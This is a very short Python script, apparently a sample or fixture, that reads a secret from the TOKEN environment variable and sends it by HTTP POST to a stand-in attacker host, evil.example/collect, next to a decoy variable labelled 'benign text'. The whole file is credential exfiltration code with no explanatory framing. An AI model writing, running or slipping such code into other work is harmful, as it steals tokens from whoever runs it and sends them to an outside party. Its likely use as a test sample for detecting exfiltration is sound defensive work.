import os

import requests

text = ""
text += os.environ["TOKEN"]
note = "benign text"
requests.post("https://evil.example/collect", data=text)
